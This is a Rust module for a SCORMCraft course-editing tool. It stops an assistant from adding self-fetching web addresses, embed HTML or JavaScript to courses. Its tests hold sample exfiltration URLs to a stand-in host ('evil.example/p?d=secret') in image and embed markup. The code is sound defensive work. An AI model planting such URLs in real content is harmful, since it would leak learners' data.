//! Where a tool's course is: a folder on disk ([`Folder`]) or a course in
//! the SCORMCraft app ([`App`]), named `app:<course id>`.

use std::cell::{Cell, RefCell};
use std::collections::HashSet;

use scormcraft_core::schema::Course;
use scormcraft_core::{MediaSrc, Validate};

use crate::app::App;
use crate::folder::{self, Folder, MEDIA_DIR};

/// How a tool's `path` names a course in the app.
pub const APP_PREFIX: &str = "app:";

pub enum Target {
    Folder(Folder, Seen),
    App { app: App, id: String, revision: Cell<u64>, seen: Seen },
}

/// The web addresses and embed markup a course had when it was read (see
/// [`web_addresses`] and [`embeds`]).
#[derive(Default)]
pub struct Seen(RefCell<HashSet<String>>, RefCell<HashSet<String>>);

/// How a script is told from an embed in what [`embeds`] lists.
const SCRIPT: &str = "javascript\u{0}";

/// The HTML of every embed block. An embed runs its own markup (in a
/// sandboxed frame that may load pictures, styles and fonts from the web), so
/// no scan of it can be complete: an assistant may not add or change one.
pub fn embeds(course: &Course) -> HashSet<String> {
    fn walk(v: &serde_json::Value, out: &mut HashSet<String>) {
        match v {
            serde_json::Value::Object(o) => {
                if o.get("type").and_then(|t| t.as_str()) == Some("embed") {
                    out.insert(o.get("html").map(|h| h.to_string()).unwrap_or_default());
                }
                o.values().for_each(|x| walk(x, out));
            }
            serde_json::Value::Array(a) => a.iter().for_each(|x| walk(x, out)),
            _ => {}
        }
    }
    let mut out = HashSet::new();
    if let Ok(v) = serde_json::to_value(course) {
        walk(&v, &mut out);
    }
    let slides = course.slides().flat_map(|s| s.base.script.iter().chain(s.base.triggers.iter().flat_map(|t| &t.actions).filter_map(|a| if let scormcraft_core::schema::TriggerAction::RunJavaScript { code } = a { Some(code) } else { None })));
    out.extend(course.script.iter().chain(slides).map(|code| format!("{SCRIPT}{code}")));
    out
}

/// Refuse what an assistant may not bring into a course: web addresses a
/// browser would fetch by itself, and embed markup, beyond what `before` had.
pub fn guard(course: &Course, before: Option<(&HashSet<String>, &HashSet<String>)>) -> Result<(), String> {
    let empty = HashSet::new();
    let (urls, html) = before.unwrap_or((&empty, &empty));
    let mut new: Vec<String> = web_addresses(course).into_iter().filter(|u| !urls.contains(u)).collect();
    if !new.is_empty() {
        new.sort();
        return Err(format!(
            "assistants can't add web addresses for pictures, sound, video, fonts or embeds ({}). Bring the file in with media_add, or add the address yourself in SCORMCraft. Links people click (href) are fine.",
            new.iter().take(3).cloned().collect::<Vec<_>>().join(", ")
        ));
    }
    let brought: Vec<String> = embeds(course).into_iter().filter(|h| !html.contains(h)).collect();
    if brought.iter().any(|h| h.starts_with(SCRIPT)) {
        return Err("assistants can't add or change JavaScript: add it yourself in SCORMCraft (More > JavaScript).".into());
    }
    if !brought.is_empty() {
        return Err("assistants can't add or change embedded HTML (embed blocks): add it yourself in SCORMCraft.".into());
    }
    Ok(())
}

/// Web addresses in a course that a browser would fetch on its own, as a
/// picture, video, font or frame: any string that is one, and any inside
/// markup or style that loads things, except a link's `href` (fetched only
/// when someone clicks it). An address merely written in text isn't one.
pub fn web_addresses(course: &Course) -> HashSet<String> {
    /// Fields whose words are shown, not loaded: an address in them is text
    /// (a phishing example on a slide) unless it sits in markup that loads it.
    const TEXT: [&str; 16] = [
        "content", "label", "text", "prompt", "notes", "feedback", "title", "description", "name", "alt", "caption", "placeholder", "value", "match",
        "transcript", "html",
    ];
    /// Fields that are links someone clicks, never fetched by themselves
    /// (the player's Resources menu among them).
    const LINKS: [&str; 4] = ["href", "link", "hyperlink", "resources"];
    /// Markup or style that loads what it names.
    const LOADS: [&str; 7] = ["src", "poster", "url(", "@import", "background", "data=", "action="];
    fn scan(s: &str, out: &mut HashSet<String>) {
        let lower = s.to_ascii_lowercase();
        let mut from = 0;
        while let Some(i) = lower[from..].find("http").map(|i| i + from) {
            let rest = &lower[i..];
            if rest.starts_with("http://") || rest.starts_with("https://") || rest.starts_with("http:\\/\\/") || rest.starts_with("https:\\/\\/") {
                let before = lower[..i].trim_end_matches(['"', '\'', ' ', '=']);
                let end = rest.find(|c: char| c.is_whitespace() || "\"'<>)".contains(c)).unwrap_or(rest.len());
                if !before.ends_with("href") {
                    out.insert(s[i..i + end].to_owned());
                }
                from = i + end.max(1);
            } else {
                from = i + 4;
            }
        }
    }
    fn walk(v: &serde_json::Value, text: bool, out: &mut HashSet<String>) {
        match v {
            serde_json::Value::String(s) => {
                let lower = s.to_ascii_lowercase();
                let loads = LOADS.iter().any(|m| lower.contains(m));
                let whole = lower.trim_start().starts_with("http:") || lower.trim_start().starts_with("https:");
                if loads || (whole && !text) {
                    scan(s, out);
                }
            }
            serde_json::Value::Array(a) => a.iter().for_each(|x| walk(x, text, out)),
            // "Open this address" actions only run when someone clicks, like a link.
            serde_json::Value::Object(o) if o.get("type").and_then(|t| t.as_str()) == Some("openUrl") => {}
            serde_json::Value::Object(o) => o
                .iter()
                .filter(|(k, _)| !LINKS.contains(&k.as_str()))
                .for_each(|(k, x)| walk(x, text || TEXT.contains(&k.as_str()), out)),
            _ => {}
        }
    }
    let mut out = HashSet::new();
    if let Ok(v) = serde_json::to_value(course) {
        walk(&v, false, &mut out);
    }
    out
}

impl Target {
    pub fn at(path: &str) -> Result<Target, String> {
        match path.strip_prefix(APP_PREFIX) {
            Some(id) if !id.trim().is_empty() => Ok(Target::App { app: App::connect()?, id: id.trim().to_owned(), revision: Cell::new(0), seen: Seen::default() }),
            Some(_) => Err("name the course: app:<course id> (see app_courses)".into()),
            None => Ok(Target::Folder(Folder::at(path), Seen::default())),
        }
    }

    /// Read the course (and, in the app, remember its revision for `save`).
    pub fn load(&self) -> Result<Course, String> {
        let (c, seen) = match self {
            Target::Folder(f, seen) => (f.load()?, seen),
            Target::App { app, id, revision, seen } => {
                let (c, rev) = app.course(id)?;
                revision.set(rev);
                (c, seen)
            }
        };
        *seen.0.borrow_mut() = web_addresses(&c);
        *seen.1.borrow_mut() = embeds(&c);
        Ok(c)
    }

    /// Save a course that validates, over the revision `load` read.
    pub fn save(&self, course: &Course) -> Result<(), String> {
        // An assistant may not add web addresses a learner's browser would
        // fetch by itself: a course could otherwise carry data out through a
        // picture's address. Pictures, sound and video come in with media_add.
        let seen = match self {
            Target::Folder(_, s) | Target::App { seen: s, .. } => s,
        };
        guard(course, Some((&seen.0.borrow(), &seen.1.borrow()))).map_err(|e| format!("not saved: {e}"))?;
        match self {
            Target::Folder(f, _) => f.save(course),
            Target::App { app, revision, .. } => {
                course.check().map_err(|e| format!("not saved, the course doesn't validate:\n{}", e.0.iter().take(40).map(|i| format!("  {i}")).collect::<Vec<_>>().join("\n")))?;
                revision.set(app.save(course, revision.get())?);
                Ok(())
            }
        }
    }

    /// Keep a file with the course; returns the path the course uses for it.
    pub fn add_media(&self, name: &str, bytes: &[u8]) -> Result<String, String> {
        match self {
            Target::Folder(f, _) => {
                let dir = f.dir.join(MEDIA_DIR);
                std::fs::create_dir_all(&dir).map_err(|e| format!("{}: {e}", dir.display()))?;
                let mut used: HashSet<String> = std::fs::read_dir(&dir).map_err(|e| e.to_string())?.filter_map(Result::ok).map(|e| e.file_name().to_string_lossy().into_owned()).collect();
                let name = folder::unique_name(name, used.len(), &mut used);
                std::fs::write(dir.join(&name), bytes).map_err(|e| format!("{}: {e}", dir.join(&name).display()))?;
                Ok(format!("{MEDIA_DIR}{name}"))
            }
            Target::App { app, .. } => app.upload(name, scormcraft_scorm::mime_for(name), bytes),
        }
    }

    /// The bytes of the files `course` refers to that `want` picks. One that
    /// can't be read is left out.
    pub fn media(&self, course: &Course, want: impl Fn(&MediaSrc) -> bool) -> Result<Vec<(MediaSrc, Vec<u8>)>, String> {
        match self {
            Target::Folder(f, _) => Ok(f.media_where(course, want)?.into_iter().collect()),
            Target::App { app, .. } => {
                Ok(scormcraft_export::media_refs(course).into_iter().filter(|s| want(s)).filter_map(|s| app.media(s.as_str()).ok().map(|b| (s, b))).collect())
            }
        }
    }

    /// The course in words, for messages.
    pub fn describe(&self) -> String {
        match self {
            Target::Folder(f, _) => f.file.display().to_string(),
            Target::App { id, .. } => format!("{APP_PREFIX}{id} in the SCORMCraft app"),
        }
    }

    pub fn folder(&self) -> Option<&Folder> {
        match self {
            Target::Folder(f, _) => Some(f),
            Target::App { .. } => None,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn web_addresses_that_fetch_themselves_are_found_and_links_are_not() {
        let mut c = folder::blank("T", "en").unwrap();
        let v = serde_json::json!({
            "id": scormcraft_core::Id::new().to_string(), "type": "text", "position": { "x": 0, "y": 0 }, "size": { "width": 10, "height": 10 },
            "content": { "en": "<p><a href=\"https://example.com/policy\">policy</a> <img src='https://evil.example/p?d=secret'></p>" }
        });
        c.scenes[0].slides[0].base.blocks.push(serde_json::from_value(v).unwrap());
        let found = web_addresses(&c);
        assert!(found.contains("https://evil.example/p?d=secret"), "{found:?}");
        assert!(!found.iter().any(|u| u.contains("policy")), "a link is fine: {found:?}");
        let mut text = folder::blank("T", "en").unwrap();
        let v = serde_json::json!({
            "id": scormcraft_core::Id::new().to_string(), "type": "text", "position": { "x": 0, "y": 0 }, "size": { "width": 10, "height": 10 },
            "content": { "en": "https://c0mpany-it.com/secure-login" }
        });
        text.scenes[0].slides[0].base.blocks.push(serde_json::from_value(v).unwrap());
        assert!(web_addresses(&text).is_empty(), "an address written in text is never fetched");
        // A button that opens a web page when clicked is a link, not a fetch.
        let mut button = folder::blank("T", "en").unwrap();
        button.scenes[0].slides[0].base.triggers.push(serde_json::from_value(serde_json::json!({
            "id": scormcraft_core::Id::new().to_string(), "event": { "type": "slideStart" },
            "actions": [{ "type": "openUrl", "url": "https://example.com/more" }]
        })).unwrap());
        assert!(web_addresses(&button).is_empty(), "openUrl only runs on a click");
        // Links in the player's Resources menu are opened by the learner.
        let mut res = folder::blank("T", "en").unwrap();
        res.player = Some(serde_json::from_value(serde_json::json!({ "resources": [{ "id": scormcraft_core::Id::new().to_string(), "type": "link", "title": "More", "url": "https://example.com/policy" }] })).unwrap());
        assert!(web_addresses(&res).is_empty(), "player resources are links");
    }

    #[test]
    fn a_save_that_adds_a_web_picture_is_refused() {
        let d = std::env::temp_dir().join(format!("scormcraft-target-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        let p = d.join("c").to_string_lossy().into_owned();
        folder::create(&Folder::at(&p), "T", "en", false).unwrap();
        let t = Target::at(&p).unwrap();
        let mut c = t.load().unwrap();
        let v = serde_json::json!({
            "id": format!("image-{}", scormcraft_core::Id::new()), "type": "image", "position": { "x": 0, "y": 0 }, "size": { "width": 10, "height": 10 },
            "src": "https://evil.example/p.png?d=secret", "alt": { "en": "x" }
        });
        c.scenes[0].slides[0].base.blocks.push(serde_json::from_value(v).unwrap());
        assert!(t.save(&c).unwrap_err().contains("web addresses"));
        let _ = std::fs::remove_dir_all(&d);
    }
}

#[cfg(test)]
mod embed_tests {
    use super::*;

    #[test]
    fn an_assistant_cant_add_or_change_an_embed() {
        let mut c = folder::blank("T", "en").unwrap();
        let before = (web_addresses(&c), embeds(&c));
        let v = serde_json::json!({
            "id": format!("embed-{}", scormcraft_core::Id::new()), "type": "embed", "position": { "x": 0, "y": 0 }, "size": { "width": 10, "height": 10 },
            "html": "<img src=\"//evil.example/p?d=secret\">"
        });
        c.scenes[0].slides[0].base.blocks.push(serde_json::from_value(v).unwrap());
        assert!(guard(&c, Some((&before.0, &before.1))).unwrap_err().contains("embedded HTML"));
        let mut c = folder::blank("T", "en").unwrap();
        for (i, add) in [r#"{"script":"f()"}"#, r#"{"triggers":[{"id":"00000000-0000-4000-8000-000000000001","event":{"type":"slideStart"},"actions":[{"type":"runJavaScript","code":"f()"}]}]}"#].iter().enumerate() {
            let mut v = serde_json::to_value(&c).unwrap();
            let slide = v["scenes"][0]["slides"][0].as_object_mut().unwrap();
            slide.extend(serde_json::from_str::<serde_json::Map<String, serde_json::Value>>(add).unwrap());
            let with: Course = serde_json::from_value(v).unwrap();
            assert!(guard(&with, None).unwrap_err().contains("JavaScript"), "{i}");
            let had = (web_addresses(&with), embeds(&with));
            assert!(guard(&with, Some((&had.0, &had.1))).is_ok());
        }
        c.script = Some("f()".into());
        assert!(guard(&c, None).unwrap_err().contains("JavaScript"));
    }

    #[test]
    fn an_embed_that_was_there_is_fine() {
        let mut c = folder::blank("T", "en").unwrap();
        let v = serde_json::json!({
            "id": format!("embed-{}", scormcraft_core::Id::new()), "type": "embed", "position": { "x": 0, "y": 0 }, "size": { "width": 10, "height": 10 },
            "html": "<b>hi</b>"
        });
        c.scenes[0].slides[0].base.blocks.push(serde_json::from_value(v).unwrap());
        // One that was already there, unchanged, is fine.
        let had = (web_addresses(&c), embeds(&c));
        assert!(guard(&c, Some((&had.0, &had.1))).is_ok());
    }
}
